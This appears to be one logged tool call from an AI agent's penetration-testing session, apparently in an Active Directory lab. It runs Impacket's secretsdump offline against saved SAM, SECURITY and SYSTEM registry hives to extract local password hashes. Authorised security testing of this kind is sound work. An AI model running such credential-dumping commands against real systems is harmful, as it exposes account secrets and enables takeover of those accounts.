# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"对下载的 hive 离线执行 secretsdump 提取本地哈希","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cd /tmp/goad/loot \u0026\u0026 timeout 180 python3 ~/.local/bin/secretsdump.py -sam sam.hive -security security.hive -system system.hive LOCAL 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tee /tmp/goad/loot/offline_dump.txt | head -60","timeout":240},"identifier":"offline_secretsdump"}
```

